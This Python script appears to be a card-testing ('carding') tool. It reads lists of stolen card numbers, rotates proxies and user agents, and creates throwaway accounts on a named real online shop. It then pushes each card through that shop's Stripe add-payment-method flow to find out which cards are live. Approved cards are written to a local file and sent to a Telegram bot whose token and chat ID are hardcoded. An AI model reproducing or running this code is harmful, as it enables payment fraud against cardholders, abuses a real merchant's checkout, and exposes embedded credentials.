import asyncio
import re
import json
import random
import aiohttp
import uuid
import warnings
from datetime import datetime
from fake_useragent import UserAgent
from colorama import init, Fore, Style

# ==========================================================
# [1] TELEGRAM CONFIGURATION
# Set your Bot Token and Chat ID here
# ==========================================================
TELEGRAM_TOKEN = "7731726163:AAFlWsY7lLWxXv7jrylBq9wPcObZIT-0f_c"
CHAT_ID = "5575401798"

# ==========================================================
# [2] LOCAL COUNTRY FLAGS DICTIONARY
# Fast lookup for country emojis to avoid API delays
# ==========================================================
FLAGS = {
    "MA": "🇲🇦", "FR": "🇫🇷", "US": "🇺🇸", "BR": "🇧🇷", "NA": "🇳🇦",
    "IN": "🇮🇳", "DE": "🇩🇪", "TH": "🇹🇭", "MX": "🇲🇽", "RU": "🇷🇺",
    "GB": "🇬🇧", "SA": "🇸🇦", "AE": "🇦🇪", "EG": "🇪🇬", "ES": "🇪🇸",
    "IT": "🇮🇹", "TR": "🇹🇷", "CA": "🇨🇦", "JP": "🇯🇵", "CN": "🇨🇳",
    "DZ": "🇩🇿", "TN": "🇹🇳", "LY": "🇱🇾", "QA": "🇶🇦", "KW": "🇰🇼"
}

# ==========================================================
# [3] SEND TELEGRAM NOTIFICATION
# Sends the formatted hit to your Telegram Bot
# ==========================================================
async def send_telegram_msg(message):
    url = f"https://api.telegram.org/bot{TELEGRAM_TOKEN}/sendMessage"
    payload = {"chat_id": CHAT_ID, "text": message, "parse_mode": "HTML"}
    async with aiohttp.ClientSession() as session:
        try:
            async with session.post(url, json=payload) as resp:
                if resp.status != 200:
                    print(f"{Fore.RED}❌ Telegram Error: {await resp.text()}")
        except Exception as e:
            print(f"{Fore.RED}⚠️ Telegram Connection Failed: {e}")

# ==========================================================
# [4] FETCH BIN/COUNTRY INFORMATION
# This is triggered ONLY when a card is Approved
# ==========================================================
async def get_bin_info(cc):
    bin_num = cc[:6]
    # Using HandyAPI (Faster than Binlist for bulk hits)
    url = f"https://api.handyapi.com/bin/{bin_num}"
    async with aiohttp.ClientSession() as session:
        try:
            async with session.get(url, timeout=5) as resp:
                if resp.status == 200:
                    data = await resp.json()
                    country_data = data.get('Country', {})
                    code = country_data.get('A2', '')
                    name = country_data.get('Name', 'Unknown')
                    brand = data.get('CardTier', 'Unknown')
                    type_c = data.get('Type', 'Unknown')
                    flag = FLAGS.get(code, "🏳️")
                    return f"{name} {flag}", brand, type_c
        except:
            pass
    return "Unknown 🏳️", "Unknown", "Unknown"


# ────────────────────────── helper functions ──────────────────────────

def gets(s, start, end):
    try:
        start_index = s.index(start) + len(start)
        end_index = s.index(end, start_index)
        return s[start_index:end_index]
    except (ValueError, AttributeError):
        return None

def generate_random_email():
    import string
    username = ''.join(random.choices(string.ascii_lowercase, k=random.randint(8, 12)))
    number = random.randint(100, 9999)
    domains = ['gmail.com', 'yahoo.com', 'outlook.com', 'protonmail.com']
    return f"{username}{number}@{random.choice(domains)}"

def generate_guid():
    return str(uuid.uuid4())

# ─────────────────────────── proxy parser ────────────────────────────

def parse_proxy_line(line: str) -> str or None:
    line = line.strip()
    if not line:
        return None
    protocol = 'http'
    if '://' in line:
        protocol, rest = line.split('://', 1)
    else:
        rest = line
    auth = None
    address = None
    if '@' in rest:
        left, right = rest.split('@', 1)
        if ':' in left and ':' not in right:
            auth = left
            address = right
        elif ':' in right and ':' not in left:
            address = left
            auth = right
        else:
            auth = left
            address = right
    else:
        parts = rest.split(':')
        if len(parts) == 2:
            host, port = parts
            address = f"{host}:{port}"
        elif len(parts) == 4:
            host, port, user, pwd = parts
            auth = f"{user}:{pwd}"
            address = f"{host}:{port}"
        else:
            return None
    if auth:
        proxy_url = f"{protocol}://{auth}@{address}"
    else:
        proxy_url = f"{protocol}://{address}"
    return proxy_url

def load_proxies(file_path: str):
    proxies = []
    try:
        with open(file_path, 'r') as f:
            for line in f:
                proxy = parse_proxy_line(line)
                if proxy:
                    proxies.append(proxy)
    except FileNotFoundError:
        print(f"{Fore.RED}❌ Proxy file not found: {file_path}")
    return proxies
# ==========================================================
# [5] STRIPE AUTH GATEWAY LOGIC
# REPLACE THIS PART WITH YOUR ORIGINAL CHECKING CODE
# ==========================================================
async def process_stripe_card(card_data, proxy_url=None):
    ua = UserAgent()
    site_url = 'https://www.eastlondonprintmakers.co.uk/my-account/add-payment-method/'
    try:
        if not site_url.startswith('http'):
            site_url = 'https://' + site_url
        timeout = aiohttp.ClientTimeout(total=70)
        connector = aiohttp.TCPConnector(ssl=False)
        async with aiohttp.ClientSession(timeout=timeout, connector=connector) as session:
            from urllib.parse import urlparse
            parsed = urlparse(site_url)
            domain = f"{parsed.scheme}://{parsed.netloc}"
            email = generate_random_email()
            headers = {
                'accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8',
                'user-agent': ua.random
            }
            resp = await session.get(site_url, headers=headers, proxy=proxy_url)
            resp_text = await resp.text()
            register_nonce = (gets(resp_text, 'woocommerce-register-nonce" value="', '"') or 
                             gets(resp_text, 'id="woocommerce-register-nonce" value="', '"') or 
                             gets(resp_text, 'name="woocommerce-register-nonce" value="', '"'))
            if register_nonce:
                username = email.split('@')[0]
                password = f"Pass{random.randint(100000, 999999)}!"
                register_data = {
                    'email': email,
                    'wc_order_attribution_source_type': 'typein',
                    'wc_order_attribution_referrer': '(none)',
                    'wc_order_attribution_utm_campaign': '(none)',
                    'wc_order_attribution_utm_source': '(direct)',
                    'wc_order_attribution_utm_medium': '(none)',
                    'wc_order_attribution_utm_content': '(none)',
                    'wc_order_attribution_utm_id': '(none)',
                    'wc_order_attribution_utm_term': '(none)',
                    'wc_order_attribution_utm_source_platform': '(none)',
                    'wc_order_attribution_utm_creative_format': '(none)',
                    'wc_order_attribution_utm_marketing_tactic': '(none)',
                    'wc_order_attribution_session_entry': site_url,
                    'wc_order_attribution_session_start_time': datetime.now().strftime('%Y-%m-%d %H:%M:%S'),
                    'wc_order_attribution_session_pages': '1',
                    'wc_order_attribution_session_count': '1',
                    'wc_order_attribution_user_agent': headers['user-agent'],
                    'woocommerce-register-nonce': register_nonce,
                    '_wp_http_referer': '/my-account/',
                    'register': 'Register'
                }
                reg_resp = await session.post(site_url, headers=headers, data=register_data, proxy=proxy_url)
                reg_text = await reg_resp.text()
                if 'customer-logout' not in reg_text and 'dashboard' not in reg_text.lower():
                    resp = await session.get(site_url, headers=headers, proxy=proxy_url)
                    resp_text = await resp.text()
                    login_nonce = gets(resp_text, 'woocommerce-login-nonce" value="', '"')
                    if login_nonce:
                        login_data = {
                            'username': username,
                            'password': password,
                            'woocommerce-login-nonce': login_nonce,
                            'login': 'Log in'
                        }
                        await session.post(site_url, headers=headers, data=login_data, proxy=proxy_url)
            add_payment_url = site_url.rstrip('/') + '/add-payment-method/'
            if '/my-account/add-payment-method' not in add_payment_url:
                add_payment_url = f"{domain}/my-account/add-payment-method/"
            headers = {'user-agent': ua.random}
            resp = await session.get(add_payment_url, headers=headers, proxy=proxy_url)
            payment_page_text = await resp.text()
            add_card_nonce = (gets(payment_page_text, 'createAndConfirmSetupIntentNonce":"', '"') or 
                             gets(payment_page_text, 'add_card_nonce":"', '"') or 
                             gets(payment_page_text, 'name="add_payment_method_nonce" value="', '"') or 
                             gets(payment_page_text, 'wc_stripe_add_payment_method_nonce":"', '"'))
            stripe_key = (gets(payment_page_text, '"key":"pk_', '"') or 
                         gets(payment_page_text, 'data-key="pk_', '"') or 
                         gets(payment_page_text, 'stripe_key":"pk_', '"') or 
                         gets(payment_page_text, 'publishable_key":"pk_', '"'))
            if not stripe_key:
                pk_match = re.search(r'pk_live_[a-zA-Z0-9]{24,}', payment_page_text)
                if pk_match:
                    stripe_key = pk_match.group(0)
            if not stripe_key:
                stripe_key = 'pk_live_VkUTgutos6iSUgA9ju6LyT7f00xxE5JjCv'
            elif not stripe_key.startswith('pk_'):
                stripe_key = 'pk_' + stripe_key
            stripe_headers = {
                'accept': 'application/json',
                'content-type': 'application/x-www-form-urlencoded',
                'origin': 'https://js.stripe.com',
                'referer': 'https://js.stripe.com/',
                'user-agent': ua.random
            }
            stripe_data = {
                'type': 'card',
                'card[number]': card_data['number'],
                'card[cvc]': card_data['cvc'],
                'card[exp_month]': card_data['exp_month'],
                'card[exp_year]': card_data['exp_year'],
                'allow_redisplay': 'unspecified',
                'billing_details[address][country]': 'AU',
                'payment_user_agent': 'stripe.js/5e27053bf5; stripe-js-v3/5e27053bf5; payment-element; deferred-intent',
                'referrer': domain,
                'client_attribution_metadata[client_session_id]': generate_guid(),
                'client_attribution_metadata[merchant_integration_source]': 'elements',
                'client_attribution_metadata[merchant_integration_subtype]': 'payment-element',
                'client_attribution_metadata[merchant_integration_version]': '2021',
                'client_attribution_metadata[payment_intent_creation_flow]': 'deferred',
                'client_attribution_metadata[payment_method_selection_flow]': 'merchant_specified',
                'client_attribution_metadata[elements_session_config_id]': generate_guid(),
                'client_attribution_metadata[merchant_integration_additional_elements][0]': 'payment',
                'guid': generate_guid(),
                'muid': generate_guid(),
                'sid': generate_guid(),
                'key': stripe_key,
                '_stripe_version': '2024-06-20'
            }
            pm_resp = await session.post('https://api.stripe.com/v1/payment_methods', headers=stripe_headers, data=stripe_data, proxy=proxy_url)
            pm_json = await pm_resp.json()
            if 'error' in pm_json:
                return False, pm_json['error']['message']
            pm_id = pm_json.get('id')
            if not pm_id:
                return False, 'Failed to create Payment Method'
            confirm_headers = {
                'accept': 'application/json, text/javascript, */*; q=0.01',
                'content-type': 'application/x-www-form-urlencoded; charset=UTF-8',
                'origin': domain,
                'x-requested-with': 'XMLHttpRequest',
                'user-agent': ua.random
            }
            endpoints = [
                {'url': f"{domain}/?wc-ajax=wc_stripe_create_and_confirm_setup_intent", 'data': {'wc-stripe-payment-method': pm_id}},
                {'url': f"{domain}/wp-admin/admin-ajax.php", 'data': {'action': 'wc_stripe_create_and_confirm_setup_intent', 'wc-stripe-payment-method': pm_id}},
                {'url': f"{domain}/?wc-ajax=add_payment_method", 'data': {'wc-stripe-payment-method': pm_id, 'payment_method': 'stripe'}}
            ]
            for endp in endpoints:
                if not add_card_nonce:
                    continue
                if 'add_payment_method' in endp['url']:
                    endp['data']['woocommerce-add-payment-method-nonce'] = add_card_nonce
                else:
                    endp['data']['_ajax_nonce'] = add_card_nonce
                endp['data']['wc-stripe-payment-type'] = 'card'
                try:
                    res = await session.post(endp['url'], data=endp['data'], headers=confirm_headers, proxy=proxy_url)
                    text = await res.text()
                    if 'success' in text:
                        js = json.loads(text)
                        if js.get('success'):
                            status = js.get('data', {}).get('status')
                            return True, f"Approved (Status: {status})"
                        else:
                            error_msg = js.get('data', {}).get('error', {}).get('message', 'Declined')
                            return False, error_msg
                except:
                    continue
            return False, 'Confirmation failed on site'
    except Exception as e:
        return False, f'System Error: {str(e)}'

# ==========================================================
# [6] INDIVIDUAL CARD HANDLER
# Checks card first, then fetches country info if LIVE
# ==========================================================
async def check_card(cc, mes, ano, cvv, proxy=None):
    # 1. Run the Stripe check
    is_live, response_msg = await process_stripe_card({'number':cc, 'exp_month':mes, 'exp_year':ano, 'cvc':cvv}, proxy)
    full_cc = f"{cc}|{mes}|{ano}|{cvv}"
    
    if is_live:
        # 2. Fetch country ONLY if card is live (To save API limit)
        print(f"{Fore.YELLOW}✨ Live found! Fetching country info...")
        country, brand, type_c = await get_bin_info(cc)
        
        # 3. Format and send the Telegram hit
        tg_text = (
            f"<b>🎯 STRIPE AUTH HIT 🎯</b>\n"
            f"━━━━━━━━━━━━━━━━━━\n"
            f"<b>💳 Card:</b> <code>{full_cc}</code>\n"
            f"<b>🌍 Country:</b> {country}\n"
            f"<b>🏢 Info:</b> {brand} | {type_c}\n"
            f"<b>✅ Status:</b> Approved\n"
            f"<b>💬 Response:</b> {response_msg}\n"
            f"━━━━━━━━━━━━━━━━━━"
        )
        await send_telegram_msg(tg_text)
        return {'cc': full_cc, 'status': f'{Fore.GREEN}✅ Approved', 'is_live': True}
    
    return {'cc': full_cc, 'status': f'{Fore.RED}❌ Declined', 'is_live': False}

# ==========================================================
# [7] MASS CHECKER ENGINE
# Handles file reading and concurrency
# ==========================================================
async def mass_check(file_path, proxies=None, concurrency=5):
    try:
        with open(file_path, 'r') as f:
            cc_lines = [l.strip() for l in f if l.strip()]
    except:
        print(f"{Fore.RED}❌ File not found."); return

    sem = asyncio.Semaphore(concurrency)
    completed = 0
    lives = 0

    async def worker(line):
        nonlocal completed, lives
        async with sem:
            parts = line.split('|')
            if len(parts) < 4: return
            proxy = random.choice(proxies) if proxies else None
            res = await check_card(parts[0], parts[1], parts[2], parts[3], proxy)
            completed += 1
            if res['is_live']:
                lives += 1
                # Save hits to a local file
                with open('hits.txt', 'a') as f: f.write(f"{res['cc']}\n")
            print(f"{Fore.CYAN}[{completed}/{len(cc_lines)}] {res['cc']} → {res['status']}")

    await asyncio.gather(*(worker(l) for l in cc_lines))
    # Final Summary Notification
    await send_telegram_msg(f"🏁 <b>Session Finished</b>\n✅ Hits: {lives}")

# ==========================================================
# [8] MAIN MENU
# Pydroid 3 Terminal Interface
# ==========================================================
def print_menu():
    print(f"""
{Fore.CYAN}{Style.BRIGHT}╔══════════════════════════════════════╗
║     💳 STRIPE AUTH CHECKER 💳        ║
╚══════════════════════════════════════╝{Style.RESET_ALL}
{Fore.YELLOW}1.{Style.RESET_ALL} 🔍 Single Check
{Fore.YELLOW}2.{Style.RESET_ALL} 📁 Mass Check from File
{Fore.YELLOW}3.{Style.RESET_ALL} ⚙️  Proxy Settings
{Fore.YELLOW}4.{Style.RESET_ALL} ❌ Exit
""")

async def main():
    proxies = []
    while True:
        print_menu()
        choice = input(f"{Fore.GREEN}👉 Select: {Style.RESET_ALL}").strip()
        if choice == '1':
            cc_in = input(f"{Fore.YELLOW}🔸 Format cc|mm|yy|cvv: {Style.RESET_ALL}").strip()
            parts = cc_in.split('|')
            if len(parts) == 4:
                print(f"{Fore.CYAN}⏳ Checking...")
                res = await check_card(parts[0], parts[1], parts[2], parts[3], proxy=random.choice(proxies) if proxies else None)
                print(f"\n📌 Status: {res['status']}\n💬 Response: {res['response']}")
            else:
                print(f"{Fore.RED}❌ Wrong Format.")
        elif choice == '2':
            path = input(f"{Fore.YELLOW}🔸 File path: {Style.RESET_ALL}").strip()
            await mass_check(path, proxies)
        elif choice == '3':
            px_path = input(f"{Fore.YELLOW}🔸 Proxy path: {Style.RESET_ALL}").strip()
            proxies = load_proxies(px_path)
            print(f"{Fore.GREEN}✅ {len(proxies)} Proxies Loaded.")
        elif choice == '4':
            break

if __name__ == "__main__":
    asyncio.run(main())
